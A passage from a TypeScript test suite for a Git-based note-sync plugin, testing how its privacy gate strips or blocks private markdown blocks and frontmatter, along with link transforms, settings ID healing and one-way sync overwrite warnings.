			expect(evaluatePrivacyGate('n.md', strayObsAfterBacktick, gate).allowed).toBe(false);
			const nestedHtmlPrivate = [
				'<!-- gitweave:private -->',
				'A',
				'<!-- gitweave:private -->',
				'B',
				'<!-- /gitweave:private -->',
				'C is still private',
				'<!-- /gitweave:private -->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nestedHtmlPrivate, gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', 'Public\n<!-- /gitweave:private -->\nAfter', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', 'Docs mention `<!-- /gitweave:private -->` inline.', gate).allowed).toBe(true);
		}

		// 38A1-7: healed target IDs never collide across mappings or duplicates while preserving unique IDs
		{
			const healed = healSettings({
				mappings: [
					{ id: 'map-a', targets: [{ owner: 'o', repo: 'r1' }, { id: 'dup', owner: 'o', repo: 'r2' }] },
					{ id: 'map-b', targets: [{ owner: 'o', repo: 'r3' }, { id: 'dup', owner: 'o', repo: 'r4' }] },
				],
			});
			const targetIds = healed.mappings.flatMap((m) => m.targets.map((t) => t.id));
			expect(targetIds).toEqual(['map-a-target-1', 'dup', 'map-b-target-1', 'dup-2']);
		}

		// 38A2-M1, M2, L1, L2, L3, L4, N2: outbound markdown transforms, inbound PDF round-trip, and de i18n label
		{
			const md = [
				'| ![[img.png\\|200]] | [[Guide\\|Custom Alias]] |',
				'![[clip.mp4]] and [[board.canvas]] and [[views.base]]',
				'![[doc.pdf#page=2]] and [[doc.pdf#page=3]]',
				'![[#Summary]] and ![[#Top#Nested]]',
				'[[Note#Übersicht]] [[Note#A & B]] [[Note#H1#H2]] [[Note#日本語の見出し]]',
				'> [!note]- Details',
				'',
				'> [!warning]-',
			].join('\n');
			const out = transformMarkdownOutbound(md, {
				profile: 'github-commonmark',
				noteRelativePath: 'notes/test.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).toContain('| ![img.png](../assets/img.png) | [Custom Alias](../Guide.md) |');
			expect(out.content).toContain('[clip.mp4](../assets/clip.mp4) and [board.canvas](../board.canvas) and [views.base](../views.base)');
			expect(out.content).not.toContain('clip.mp4.md');
			expect(out.content).not.toContain('board.canvas.md');
			expect(out.content).not.toContain('views.base.md');
			expect(out.content).toContain('![doc.pdf#page=2](../assets/doc.pdf#page=2)');
			expect(out.content).toContain('[doc.pdf](../assets/doc.pdf#page=3)');
			expect(out.referencedAssets).toEqual(['img.png', 'clip.mp4', 'doc.pdf']);
			expect(out.content).toContain('[Summary](#summary) and [Nested](#nested)');
			expect(out.content).not.toContain('(.md#summary)');
			expect(out.content).toContain('[Note](../Note.md#übersicht)');
			expect(out.content).toContain('[Note](../Note.md#a--b)');
			expect(out.content).toContain('[Note](../Note.md#h2)');
			expect(out.content).toContain('[Note](../Note.md#日本語の見出し)');
			expect(out.content).toContain('> [!NOTE]\n> **Details**');
			expect(out.content).not.toContain('**- Details**');
			expect(out.content).toContain('> [!WARNING]');
			expect(out.content).not.toContain('**-**');

			const pdfBack = transformMarkdownInbound('See ![doc.pdf#page=2](../assets/doc.pdf#page=2).', {
				profile: 'github-commonmark',
				noteRelativePath: 'notes/test.md',
				assetRemoteDir: 'assets',
			});
			expect(pdfBack).toBe('See ![[assets/doc.pdf#page=2]].');

			expect(de.transformQuartz).toBe('Veröffentlichung als statische Website (Links und Assets)');
		}

		// 38A2-L5: one-way push-only and pull-only divergent operations carry explicit disclosure reasons
		{
			const tracked = {
				path: 'note.md',
				localBlobSha: 'base-sha',
				remoteBlobSha: 'base-sha',
				baseBlobSha: 'base-sha',
				lastSyncedAt: '2026-12-24T00:00:00Z',
				encrypted: false,
			};
			const pushDiverged = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'push-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'note.md': tracked },
				localFiles: { 'note.md': { path: 'note.md', sha: 'local-sha', byteLength: 10, textContent: 'local' } },
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'remote-sha', byteLength: 12 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(pushDiverged.operations[0]?.kind).toBe('push-update');
			expect(pushDiverged.operations[0]?.reason).toMatch(/Push-only mapping overwrites divergent remote changes/i);

			const pushDeleteDiverged = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'push-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'note.md': tracked },
				localFiles: {},
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'remote-sha', byteLength: 12 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(pushDeleteDiverged.operations[0]?.kind).toBe('push-delete');
			expect(pushDeleteDiverged.operations[0]?.reason).toMatch(/Push-only mapping deletes remote file/i);

			const pullDiverged = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'note.md': tracked },
				localFiles: { 'note.md': { path: 'note.md', sha: 'local-sha', byteLength: 10, textContent: 'local' } },
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'remote-sha', byteLength: 12 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(pullDiverged.operations[0]?.kind).toBe('pull-update');
			expect(pullDiverged.operations[0]?.reason).toMatch(/Pull-only mapping overwrites local content that differs/i);
		}

		// 38A2-N1: empty-file and zero-context diff hunk headers match unified diff coordinates
		{
			const addedFile = computeLineDiff('', 'line 1\nline 2');
			expect(addedFile.hunks[0]?.oldStart).toBe(0);
			expect(addedFile.hunks[0]?.oldCount).toBe(0);
			expect(addedFile.hunks[0]?.newStart).toBe(1);
			expect(addedFile.hunks[0]?.newCount).toBe(2);

			const deletedFile = computeLineDiff('only line', '');
			expect(deletedFile.hunks[0]?.oldStart).toBe(1);
			expect(deletedFile.hunks[0]?.oldCount).toBe(1);
			expect(deletedFile.hunks[0]?.newStart).toBe(0);
			expect(deletedFile.hunks[0]?.newCount).toBe(0);

			const zeroCtxInsert = computeLineDiff('a\nb', 'a\nx\nb', 0);
			expect(zeroCtxInsert.hunks[0]?.oldStart).toBe(1);
			expect(zeroCtxInsert.hunks[0]?.oldCount).toBe(0);
			expect(zeroCtxInsert.hunks[0]?.newStart).toBe(2);
			expect(zeroCtxInsert.hunks[0]?.newCount).toBe(1);
		}
	});

	it('Round-39 39A1/39A2: hardens nested %%private, root-column flow continuations, colon exclude keys, reserved ID healing, multi-line publish, flow apostrophes, trailing comments, attachment routing, parens URI encoding, trailing #, and one-sided one-way reasons', () => {
		// 39A1-1..3, 5..7: frontmatter-gate hardening
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true, stripPrivateBlocks: true };

			// 39A1-1: nested %%private opener fails closed while adjacent valid blocks still strip cleanly
			const nestedObs = '%%private\nsecret one\n%%private\nsecret two\n%%';
			expect(evaluatePrivacyGate('n.md', nestedObs, gate).allowed).toBe(false);
			const adjacentObs = evaluatePrivacyGate('n.md', 'A %%private one %%%%private two %% B', gate);
			expect(adjacentObs.allowed).toBe(true);
			expect(adjacentObs.strippedBlockCount).toBe(2);
			expect(adjacentObs.transformedContent).toBe('A  B');

			// 39A1-2: unclosed flow collection cannot absorb root-column private: true or trailing , private: true]
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [work, internal\nprivate: true\nrelated: Project X]\n---\nSecret', gate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [[a\n], private: true]\n---\nSecret', gate).allowed,
			).toBe(false);

			// 39A1-3: custom exclude key containing a colon matches in closed YAML frontmatter
			expect(
				evaluatePrivacyGate('n.md', '---\ngw:sync: false\n---\nSecret', {
					...gate,
					excludeFrontmatterKey: 'gw:sync',
				}).allowed,
			).toBe(false);

			// 39A1-5: multi-line quoted and plain publish values do not satisfy requirePublishFrontmatter
			const pubGate = { ...gate, requirePublishFrontmatter: true };
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: "true\n  after legal review"\n---\nDraft', pubGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\n  after legal review\n---\nDraft', pubGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: "true"\n  extra\n---\nDraft', pubGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\n---\nLive', pubGate).allowed,
			).toBe(true);

			// 39A1-6: plain apostrophe inside flow items (single-line and multi-line) does not falsely open a quote
			expect(evaluatePrivacyGate('n.md', "---\naliases: [Rock 'n Roll]\n---\nPublic", gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', "---\naliases: [Rock\n  'n Roll]\n---\nPublic", gate).allowed).toBe(true);

			// 39A1-7: trailing comment containing colon on multi-line plain scalar stays allowed
			expect(
				evaluatePrivacyGate('n.md', '---\nsummary: first line\n  second line # see: docs\n---\nPublic', gate).allowed,
			).toBe(true);
		}

		// 39A1-4: ID healing reserves explicit IDs before assigning fallback/suffixed IDs
		{
			const healed = healSettings({
				accounts: [{ kind: 'github', label: 'A' }, { id: 'acct-1', kind: 'github', label: 'B' }],
				mappings: [
					{
						id: 'map-1',
						targets: [
							{ id: 'tgt-x', owner: 'o', repo: 'r1' },
							{ id: 'tgt-x', owner: 'o', repo: 'r2' },
							{ id: 'tgt-x-2', owner: 'o', repo: 'r3' },
						],
					},
				],
			});
			expect(healed.accounts.map((a) => a.id)).toEqual(['acct-1-2', 'acct-1']);
			expect(healed.mappings[0]?.targets.map((t) => t.id)).toEqual(['tgt-x', 'tgt-x-3', 'tgt-x-2']);
		}

		// 39A2-F1, F3, F4: bare media/image routing consistency, parentheses encoding round-trip, and trailing # heading anchors
		{
			const md = '![[image (1).png]] [[photo.png]] ![[clip.mp4]] [[clip.mp4]] [[Note#C#]] [[Note###]] ![[#C#]]';
			const out = transformMarkdownOutbound(md, {
				profile: 'github-commonmark',
				noteRelativePath: 'notes/page.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).toContain('![image (1).png](../assets/image%20%281%29.png)');
			expect(out.content).toContain('[photo.png](../assets/photo.png)');
			expect(out.content).toContain('[clip.mp4](../assets/clip.mp4)');
			expect(out.content).toContain('[Note](../Note.md#c)');
			expect(out.content).toContain('[Note](../Note.md)');
			expect(out.content).not.toContain('Note.md# ');
			expect(out.content).toContain('[C](#c)');

			const back = transformMarkdownInbound('![image (1).png](../assets/image%20%281%29.png)', {
				profile: 'github-commonmark',
				noteRelativePath: 'notes/page.md',
				assetRemoteDir: 'assets',
			});
			expect(back).toBe('![[assets/image (1).png]]');
		}

		// 39A2-F2: one-way push-only and pull-only disclose one-sided overwrites while keeping unmodified inbound-transformed notes clean
		{
			const tracked = {
				path: 'note.md',
				localBlobSha: 'base-sha',
				remoteBlobSha: 'base-sha',
				baseBlobSha: 'base-sha',
				lastSyncedAt: '2026-12-24T00:00:00Z',
				encrypted: false,
			};
			const pushOverRemoteEdit = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'push-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'note.md': tracked },
				localFiles: { 'note.md': { path: 'note.md', sha: 'base-sha', byteLength: 10, textContent: 'base' } },
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'remote-new', byteLength: 12 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(pushOverRemoteEdit.operations[0]?.kind).toBe('push-update');
			expect(pushOverRemoteEdit.operations[0]?.reason).toMatch(/Push-only mapping overwrites remote changes/i);

			const pullRevertLocalEdit = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c1',
				baseFiles: { 'note.md': tracked },
				localFiles: { 'note.md': { path: 'note.md', sha: 'local-edit', byteLength: 12, textContent: 'edited' } },
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'base-sha', byteLength: 10 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(pullRevertLocalEdit.operations[0]?.kind).toBe('pull-update');
			expect(pullRevertLocalEdit.operations[0]?.reason).toMatch(/Pull-only mapping resets local content that differs/i);

			// Unmodified inbound-transformed note (localBlobSha === local.sha) does NOT get a false overwrite warning on remote pull-update
			const inboundUnmodified = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: {
					'note.md': {
						...tracked,
						localBlobSha: 'local-transformed-sha',
					},
				},
				localFiles: {
					'note.md': { path: 'note.md', sha: 'local-transformed-sha', byteLength: 10, textContent: 'local' },
				},
				remoteFiles: { 'note.md': { path: 'note.md', sha: 'remote-v2', byteLength: 12 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(inboundUnmodified.operations[0]?.kind).toBe('pull-update');
			expect(inboundUnmodified.operations[0]?.reason).toBeUndefined();
		}
	});

	it('Round-40 40A1/40A2/40B2: blocks cross-syntax private overlaps, strips trailing colons on exclude keys, preserves namespaced YAML keys, fixes encrypted pull-only warnings, and isolates retargeted sync baselines', async () => {
		// 40A1-1: cross-syntax overlapping HTML and %%private blocks fail closed; complete nested %%private x%% inside HTML passes
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true, stripPrivateBlocks: true };
			const htmlClosesOverObs = [
				'<!-- gitweave:private -->',
				'%%private',
				'alpha',
				'<!-- /gitweave:private -->',
				'beta',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', htmlClosesOverObs, gate).allowed).toBe(false);

			const obsContainsHtmlOpen = '%%private a <!-- gitweave:private --> b %%\nc';
			expect(evaluatePrivacyGate('n.md', obsContainsHtmlOpen, gate).allowed).toBe(false);

			const completeNestedInHtml = [
				'Before',
				'<!-- gitweave:private -->',
				'outer',
				'%%private inner %%',
				'more outer',
				'<!-- /gitweave:private -->',
				'After',
			].join('\n');
			const nestedRes = evaluatePrivacyGate('n.md', completeNestedInHtml, gate);
			expect(nestedRes.allowed).toBe(true);
			expect(nestedRes.strippedBlockCount).toBe(1);
			expect(nestedRes.transformedContent).toContain('Before');
			expect(nestedRes.transformedContent).toContain('After');
			expect(nestedRes.transformedContent).not.toContain('inner');
			expect(nestedRes.transformedContent).not.toContain('outer');
		}

		// 40A1-3: trailing colons on excludeFrontmatterKey are normalized in both healer and gate
		{
			const healed = healSettings({
				mappings: [{ privacyGate: { excludeFrontmatterKey: 'sync: ' } }],
			});
			expect(healed.mappings[0]?.privacyGate.excludeFrontmatterKey).toBe('sync');
			expect(
				evaluatePrivacyGate('n.md', '---\nsync: false\n---\nSecret', {
					...DEFAULT_PRIVACY_GATE,
					excludeFrontmatterKey: 'sync:',
				}).allowed,
			).toBe(false);
		}

		// 40A1-4: namespaced YAML keys do not collide as duplicates while compact private:true and gw:sync:false still block
		{
			const pubGate = { ...DEFAULT_PRIVACY_GATE, enabled: true, requirePublishFrontmatter: true };
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\npublish:date: 2026-01-01\n---\nLive', pubGate).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\nsync:id: 5\nsync:rev: 7\n---\nPublic', DEFAULT_PRIVACY_GATE).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\ngw:sync: true\ngw:sync:rev: 3\n---\nPublic', {
					...DEFAULT_PRIVACY_GATE,
					excludeFrontmatterKey: 'gw:sync',
				}).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\nprivate:true # note: x\n---\nSecret', DEFAULT_PRIVACY_GATE).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ngw:sync:false\n---\nSecret', {
					...DEFAULT_PRIVACY_GATE,
					excludeFrontmatterKey: 'gw:sync',
				}).allowed,
			).toBe(false);
		}

		// 40A2-F1: encrypted pull-only does not emit false overwrite reasons on unmodified files, but still warns on real local edits
		{
			const encryptedTracked = {
				path: 'secret.md',
				localBlobSha: 'plain-sha-v1',
				remoteBlobSha: 'cipher-sha-v1',
				baseBlobSha: 'cipher-sha-v1',
				lastSyncedAt: '2026-12-24T00:00:00Z',
				encrypted: true,
			};

			// Unmodified encrypted local (engine represents local.sha as tracked.remoteBlobSha) + remote update -> no warning reason
			const unmodUpdate = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'secret.md': encryptedTracked },
				localFiles: { 'secret.md': { path: 'secret.md', sha: 'cipher-sha-v1', byteLength: 20, textContent: 'v1' } },
				remoteFiles: { 'secret.md': { path: 'secret.md', sha: 'cipher-sha-v2', byteLength: 24 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(unmodUpdate.operations[0]?.kind).toBe('pull-update');
			expect(unmodUpdate.operations[0]?.reason).toBeUndefined();

			// Modified encrypted local + remote update -> warns
			const modUpdate = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'secret.md': encryptedTracked },
				localFiles: { 'secret.md': { path: 'secret.md', sha: 'plain-sha-edited', byteLength: 22, textContent: 'edited' } },
				remoteFiles: { 'secret.md': { path: 'secret.md', sha: 'cipher-sha-v2', byteLength: 24 } },
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(modUpdate.operations[0]?.kind).toBe('pull-update');
			expect(modUpdate.operations[0]?.reason).toMatch(/Pull-only mapping overwrites local content that differs/i);

			// Unmodified encrypted local + remote delete -> no warning reason
			const unmodDelete = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'secret.md': encryptedTracked },
				localFiles: { 'secret.md': { path: 'secret.md', sha: 'cipher-sha-v1', byteLength: 20, textContent: 'v1' } },
				remoteFiles: {},
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(unmodDelete.operations[0]?.kind).toBe('pull-delete');
			expect(unmodDelete.operations[0]?.reason).toBeUndefined();

			// Modified encrypted local + remote delete -> warns
			const modDelete = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'posido/vault@main',
				direction: 'pull-only',
				localFolderExists: true,
				baseCommitSha: 'c1',
				remoteCommitSha: 'c2',
				baseFiles: { 'secret.md': encryptedTracked },
				localFiles: { 'secret.md': { path: 'secret.md', sha: 'plain-sha-edited', byteLength: 22, textContent: 'edited' } },
				remoteFiles: {},
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(modDelete.operations[0]?.kind).toBe('pull-delete');
			expect(modDelete.operations[0]?.reason).toMatch(/Pull-only mapping moves a local file that differs/i);
		}

		// 41A1-1: stray close marker inside a fence after an earlier stripped private block fails closed while full doc examples stay allowed
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true, stripPrivateBlocks: true };
			const htmlFenceLeak = [
				'<!-- gitweave:private -->',
				'```',
				'<!-- /gitweave:private -->',
				'```',
				'SECRET TEXT',
				'<!-- /gitweave:private -->',
				'',
				'```js',
				'code',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', htmlFenceLeak, gate).allowed).toBe(false);

			const obsMermaidLeak = [
				'%%private',
				'```mermaid',
				'%% comment',
				'```',
				'SECRET TEXT',
				'%%/private%%',
				'',
				'```js',
				'code',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', obsMermaidLeak, gate).allowed).toBe(false);

			const validDocFenceAfterStripped = [
				'<!-- gitweave:private -->',
				'internal',
				'<!-- /gitweave:private -->',
				'',
				'```md',
				'<!-- gitweave:private -->',
				'example',
				'<!-- /gitweave:private -->',
				'```',
			].join('\n');
			const docRes = evaluatePrivacyGate('n.md', validDocFenceAfterStripped, gate);
			expect(docRes.allowed).toBe(true);
			expect(docRes.strippedBlockCount).toBe(1);
			expect(docRes.transformedContent).not.toContain('internal');
			expect(docRes.transformedContent).toContain('example');

			// 42A1-1 & 42A1-2: private blocks closing inside an inner fence (Mermaid %% comment, %%{init}%%, HTML close) fail closed; balanced inner fence without %% passes
			const mermaidBareCloseLeak = [
				'%%private',
				'secret intro',
				'```mermaid',
				'graph TD',
				'%% internal topology',
				'A[prod-db] --> B[vault]',
				'```',
				'more secret text',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', mermaidBareCloseLeak, gate).allowed).toBe(false);

			const mermaidInitLeak = [
				'%%private',
				'```mermaid',
				'%%{init: {"theme": "dark"}}%%',
				'```',
				'secret tail',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', mermaidInitLeak, gate).allowed).toBe(false);

			const orderedFenceCloseBeforeOpen = [
				'<!-- gitweave:private -->',
				'secret one',
				'```html',
				'<!-- /gitweave:private -->',
				'```',
				'secret two',
				'<!-- /gitweave:private --> public <!-- gitweave:private -->',
				'secret three',
				'<!-- /gitweave:private -->',
				'',
				'```js',
				'code',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', orderedFenceCloseBeforeOpen, gate).allowed).toBe(false);

			const balancedInnerFence = [
				'Visible before',
				'%%private',
				'```js',
				'const secret = 1;',
				'```',
				'%%',
				'Visible after',
			].join('\n');
			const balancedRes = evaluatePrivacyGate('n.md', balancedInnerFence, gate);
			expect(balancedRes.allowed).toBe(true);
			expect(balancedRes.strippedBlockCount).toBe(1);
			expect(balancedRes.transformedContent).toContain('Visible before');
			expect(balancedRes.transformedContent).toContain('Visible after');
			expect(balancedRes.transformedContent).not.toContain('const secret');

			const quotedMermaidLeak = [
				'%%private',
				'> ```mermaid',
				'%% internal topology',
				'> ```',
				'more secret',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedMermaidLeak, gate).allowed).toBe(false);

			const balancedQuotedInnerFence = [
				'Visible before',
				'%%private',
				'> ```js',
				'> const secret = 1;',
				'> ```',
				'%%',
				'Visible after',
			].join('\n');
			const balancedQuotedRes = evaluatePrivacyGate('n.md', balancedQuotedInnerFence, gate);
			expect(balancedQuotedRes.allowed).toBe(true);
			expect(balancedQuotedRes.strippedBlockCount).toBe(1);
			expect(balancedQuotedRes.transformedContent).not.toContain('const secret');

			// 43A1-1: tab, 4-space, and nested-list indented Mermaid fences inside %%private fail closed; balanced indented fences pass
			const tabListMermaidLeak = [
				'%%private',
				'- Architecture',
				'\t```mermaid',
				'\t%% internal comment',
				'\tA[secret host] --> B',
				'\t```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', tabListMermaidLeak, gate).allowed).toBe(false);

			const fourSpaceListMermaidLeak = [
				'%%private',
				'  - Nested item',
				'    ```mermaid',
				'    %%{init: {"theme": "dark"}}%%',
				'    ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fourSpaceListMermaidLeak, gate).allowed).toBe(false);

			const balancedTabListFence = [
				'Visible before',
				'%%private',
				'- Architecture',
				'\t```js',
				'\tconst secret = 1;',
				'\t```',
				'%%',
				'Visible after',
			].join('\n');
			const balancedTabRes = evaluatePrivacyGate('n.md', balancedTabListFence, gate);
			expect(balancedTabRes.allowed).toBe(true);
			expect(balancedTabRes.strippedBlockCount).toBe(1);
			expect(balancedTabRes.transformedContent).not.toContain('const secret');

			// 43A1-2: %% or HTML close inside inline backtick code span inside private block fails closed
			const inlineCodeObsidianLeak = ['%%private', 'Use `%%{init}%%` on the secret host', 'db-internal.example', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', inlineCodeObsidianLeak, gate).allowed).toBe(false);

			const inlineCodeHtmlLeak = ['<!-- gitweave:private -->', 'Closer: `<!-- /gitweave:private -->`', '', 'secret', '<!-- /gitweave:private -->'].join('\n');
			expect(evaluatePrivacyGate('n.md', inlineCodeHtmlLeak, gate).allowed).toBe(false);

			// 43A1-3: inner list fence exited by paragraph before unindented fence + %% comment fails closed
			const exitedInnerListLeak = [
				'%%private',
				'- ```text',
				'  a',
				'para',
				'```',
				'%% comment',
				'secret',
				'```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', exitedInnerListLeak, gate).allowed).toBe(false);

			// 43A1-4: separate HTML/Obsidian fence depths and bare %% decrements catch orphan HTML close after %%private demo%%
			const separateDepthLeak = [
				'<!-- gitweave:private -->',
				'first',
				'<!-- /gitweave:private -->',
				'',
				'```text',
				'%%private demo%%',
				'<!-- /gitweave:private -->',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', separateDepthLeak, gate).allowed).toBe(false);

			const validDocObsidianAndHtml = [
				'<!-- gitweave:private -->',
				'hidden',
				'<!-- /gitweave:private -->',
				'',
				'```md',
				'%%private demo%%',
				'<!-- gitweave:private -->',
				'example',
				'<!-- /gitweave:private -->',
				'```',
				'',
				'```mermaid',
				'graph TD',
				'%% public mermaid comment',
				'A --> B',
				'```',
			].join('\n');
			const validDocRes = evaluatePrivacyGate('n.md', validDocObsidianAndHtml, gate);
			expect(validDocRes.allowed).toBe(true);
			expect(validDocRes.strippedBlockCount).toBe(1);
			expect(validDocRes.transformedContent).not.toContain('hidden');
			expect(validDocRes.transformedContent).toContain('public mermaid comment');

			// 44A1-1: multi-line inline code span straddling %% inside private block (both directions) fails closed
			const multilineInlineBeforeClose = ['%%private', 'secret `foo', 'bar %% baz` more secret', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineInlineBeforeClose, gate).allowed).toBe(false);

			const multilineInlineAfterClose = ['%%private', 'secret `foo %% bar', 'baz` more secret', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineInlineAfterClose, gate).allowed).toBe(false);

			// 44A1-2 & 48A1-3: lone fence inside Type 2 HTML comment block never masks a later private block (secret is stripped),
			// while lone fences inside inline HTML comments or Obsidian %% comments fail closed
			const htmlCommentLoneFence = [
				'<!--',
				'```js',
				'old draft',
				'-->',
				'%%private',
				'secret',
				'%%',
				'```js',
				'code',
				'```',
			].join('\n');
			const htmlCommentRes = evaluatePrivacyGate('n.md', htmlCommentLoneFence, gate);
			expect(htmlCommentRes.allowed).toBe(true);
			expect(htmlCommentRes.strippedBlockCount).toBe(1);
			expect(htmlCommentRes.transformedContent).not.toContain('secret');

			const inlineHtmlCommentLoneFence = [
				'note <!--',
				'```js',
				'old draft',
				'-->',
				'%%private',
				'secret',
				'%%',
				'```js',
				'code',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', inlineHtmlCommentLoneFence, gate).allowed).toBe(false);

			const obsCommentLoneFence = [
				'%%',
				'```js',
				'old draft',
				'%%',
				'%%private',
				'secret',
				'%%',
				'```js',
				'code',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', obsCommentLoneFence, gate).allowed).toBe(false);

			// 44A1-3: list fence containing `>` code line stays inside fence (both inside and outside private blocks)
			const listFenceWithQuoteLine = ['Visible', '%%private', '- ```md', '  > quoted', '  ```', '%%'].join('\n');
			const listQuoteRes = evaluatePrivacyGate('n.md', listFenceWithQuoteLine, gate);
			expect(listQuoteRes.allowed).toBe(true);
			expect(listQuoteRes.strippedBlockCount).toBe(1);
			expect(listQuoteRes.transformedContent).not.toContain('quoted');

			// 44A1-4: 1-3 column continuation fence inside private block requires matching indentation on closer
			const twoSpaceListFenceLeak = [
				'- %%private',
				'  ```js',
				'  a',
				'```',
				'%% note',
				'more secret',
				'```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', twoSpaceListFenceLeak, gate).allowed).toBe(false);

			// 45A1-1: inner fence closer never pollutes backtick state; mismatched runs never mask `%%`; adjacent fenced private blocks pass
			const afterInnerFenceInlineLeak = [
				'%%private',
				'```',
				'code',
				'```',
				'Use `%%` as delimiter',
				'',
				'secret',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', afterInnerFenceInlineLeak, gate).allowed).toBe(false);

			const mismatchedBacktickMaskLeak = ['%%private', 'a `` b', 'use `%%` here', 'secret', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', mismatchedBacktickMaskLeak, gate).allowed).toBe(false);

			const consecutiveFencedPrivateBlocks = [
				'Visible',
				'%%private',
				'```',
				'code',
				'```',
				'%%',
				'%%private',
				'second secret',
				'%%',
			].join('\n');
			const consecRes = evaluatePrivacyGate('n.md', consecutiveFencedPrivateBlocks, gate);
			expect(consecRes.allowed).toBe(true);
			expect(consecRes.strippedBlockCount).toBe(2);
			expect(consecRes.transformedContent).not.toContain('second secret');

			// 45A1-2: exact CommonMark 6.1 backtick matching prevents nested run overwrite both outside and inside private blocks
			const nestedBacktickOuter = [
				'` a `` b',
				'c `` d` <!-- gitweave:private -->secret<!-- /gitweave:private --> `e`',
			].join('\n');
			const nestedOuterRes = evaluatePrivacyGate('n.md', nestedBacktickOuter, gate);
			expect(nestedOuterRes.allowed).toBe(true);
			expect(nestedOuterRes.strippedBlockCount).toBe(1);
			expect(nestedOuterRes.transformedContent).not.toContain('secret');

			const nestedBacktickInnerLeak = ['%%private', 'Use `%% `` x', 'foo` secret', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', nestedBacktickInnerLeak, gate).allowed).toBe(false);

